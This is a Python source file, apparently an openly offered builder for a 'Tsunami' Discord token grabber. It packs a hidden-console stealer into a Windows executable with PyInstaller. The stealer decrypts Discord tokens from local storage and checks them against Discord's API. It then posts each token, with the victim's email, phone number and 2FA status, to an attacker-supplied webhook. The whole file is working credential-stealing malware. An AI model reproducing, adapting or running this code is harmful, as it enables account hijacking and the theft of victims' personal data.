import os
import subprocess
import shutil
import time
import sys
from rich import print
from rich.prompt import Prompt

STEALER_CODE = """import os, re, json, requests, ctypes, sys
from base64 import b64decode
from json import loads
from win32crypt import CryptUnprotectData
from Crypto.Cipher import AES

WEBHOOK_URL = "{WEBHOOK}"

def hide_console():
    if sys.platform == "win32":
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

def get_master_key(path):
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = loads(f.read())
        key = b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return CryptUnprotectData(key, None, None, None, 0)[1]
    except: return None

def decrypt_token(buff, master_key):
    try:
        iv = buff[3:15]
        payload = buff[15:]
        cipher = AES.new(master_key, AES.MODE_GCM, iv)
        return cipher.decrypt(payload)[:-16].decode()
    except: return None

def grab_tokens():
    tokens = []
    seen = set()
    roaming = os.getenv("APPDATA")
    paths = {
        "Discord": roaming + "\\\\discord\\\\Local Storage\\\\leveldb\\\\",
        "Discord Canary": roaming + "\\\\discordcanary\\\\Local Storage\\\\leveldb\\\\",
        "Discord PTB": roaming + "\\\\discordptb\\\\Local Storage\\\\leveldb\\\\",
    }
    enc_regex = r'dQw4w9WgXcQ:[^\"]*'
    plain_regex = r'[\\\\w-]{24}\\\\.([\\\\w-]){6}\\\\.([\\\\w-]){25,110}'

    for name, path in paths.items():
        if not os.path.exists(path): continue
        disc = name.replace(" ", "").lower()
        mk_path = f"{roaming}\\\\{disc}\\\\Local State"
        master_key = get_master_key(mk_path) if os.path.exists(mk_path) else None

        for file in os.listdir(path):
            if not file.endswith((".log", ".ldb")): continue
            filepath = os.path.join(path, file)
            try:
                with open(filepath, "r", errors="ignore") as f:
                    content = f.read()
                    for match in re.findall(enc_regex, content):
                        try:
                            enc_data = b64decode(match.split("dQw4w9WgXcQ:")[1])
                            token = decrypt_token(enc_data, master_key)
                            user = validate_token(token)
                            if user and user["id"] not in seen:
                                seen.add(user["id"])
                                tokens.append((token, user))
                        except: pass
                    for token in re.findall(plain_regex, content):
                        user = validate_token(token)
                        if user and user["id"] not in seen:
                            seen.add(user["id"])
                            tokens.append((token, user))
            except: pass
    return tokens

def validate_token(token):
    try:
        headers = {"Authorization": token, "Content-Type": "application/json"}
        r = requests.get("https://discord.com/api/v9/users/@me", headers=headers, timeout=5)
        if r.status_code == 200:
            return r.json()
    except: pass
    return None

def send_to_webhook(tokens):
    if not tokens: return
    data = {
        "content": "**[ INFO ] Token collected successfully**",
        "username": "_.1Tsunami Token Grabber",
        "embeds": []
    }
    for token, user in tokens:
        nitro = "X" if user.get('premium_type') else "O"
        embed = {
            "title": f"{user['username']}#{user['discriminator']}",
            "color": 0xff0000,
            "thumbnail": {"url": f"https://cdn.discordapp.com/avatars/{user['id']}/{user['avatar']}.png?size=256"} if user.get("avatar") else {},
            "fields": [
                {"name": "ID", "value": user['id'], "inline": True},
                {"name": "Email", "value": user.get('email', 'X'), "inline": True},
                {"name": "Phone Number", "value": user.get('phone', 'X'), "inline": True},
                {"name": "Nitro", "value": nitro, "inline": True},
                {"name": "2FA", "value": "Activation" if user.get('mfa_enabled') else "Deactivation", "inline": True},
                {"name": "Token", "value": f"```{token}```", "inline": False}
            ]
        }
        data["embeds"].append(embed)
    try:
        requests.post(WEBHOOK_URL, json=data, timeout=10)
    except: pass

def main():
    hide_console()
    results = grab_tokens()
    if results:
        send_to_webhook(results)

if __name__ == "__main__":
    main()
"""

def build_exe():
    print('''[#9AB7D3]
 ███████████                                                          ███ 
▒█▒▒▒███▒▒▒█                                                         ▒▒▒  
▒   ▒███  ▒   █████  █████ ████ ████████    ██████   █████████████   ████ 
    ▒███     ███▒▒  ▒▒███ ▒███ ▒▒███▒▒███  ▒▒▒▒▒███ ▒▒███▒▒███▒▒███ ▒▒███ 
    ▒███    ▒▒█████  ▒███ ▒███  ▒███ ▒███   ███████  ▒███ ▒███ ▒███  ▒███ 
    ▒███     ▒▒▒▒███ ▒███ ▒███  ▒███ ▒███  ███▒▒███  ▒███ ▒███ ▒███  ▒███ 
    █████    ██████  ▒▒████████ ████ █████▒▒████████ █████▒███ █████ █████
   ▒▒▒▒▒    ▒▒▒▒▒▒    ▒▒▒▒▒▒▒▒ ▒▒▒▒ ▒▒▒▒▒  ▒▒▒▒▒▒▒▒ ▒▒▒▒▒ ▒▒▒ ▒▒▒▒▒ ▒▒▒▒▒ 
[/#9AB7D3]                                                                                                                               
''')
    webhook = input("Webhook Link : ").strip()
    exeName = input("Exe Name : ")
    
    if not webhook or "discord.com/api/webhooks" not in webhook:
        print("Error: a valid webhook URL")
        sys.exit(1)

    exe_name = f"{exeName}.exe"
    stub_path = "stub.py"
    final_code = STEALER_CODE.replace("{WEBHOOK}", webhook)

    print("stub.py Generating...")
    with open(stub_path, "w", encoding="utf-8") as f:
        f.write(final_code)

    print("PyInstaller Building... ( 20s ~ 40s )")
    cmd = [
        "pyinstaller",
        "--onefile",
        "--noconsole",
        "--icon=NONE",
        f"--name={exe_name}",
        stub_path
    ]
    result = subprocess.run(cmd, capture_output=True, text=True)

    if result.returncode != 0:
        print(f"Build Failed:\n{result.stderr}")
        sys.exit(1)

    built_exe = os.path.join("dist", exe_name)
    if not os.path.exists(built_exe):
        time.sleep(5)
        if not os.path.exists(built_exe):
            print("Failed: exe not generated")
            sys.exit(1)

    current_dir = os.getcwd()
    final_path = os.path.join(current_dir, exe_name)
    if os.path.exists(final_path):
        os.remove(final_path)
    shutil.copy(built_exe, final_path)

    print(f"EXE name: {exe_name}")
    print(f"EXE path: {final_path}\n")

    for path in [stub_path, "stub.spec"]:
        if os.path.exists(path): os.remove(path)
    for folder in ["build", "dist", "__pycache__"]:
        if os.path.exists(folder):
            try: shutil.rmtree(folder)
            except: pass

if __name__ == "__main__":
    build_exe()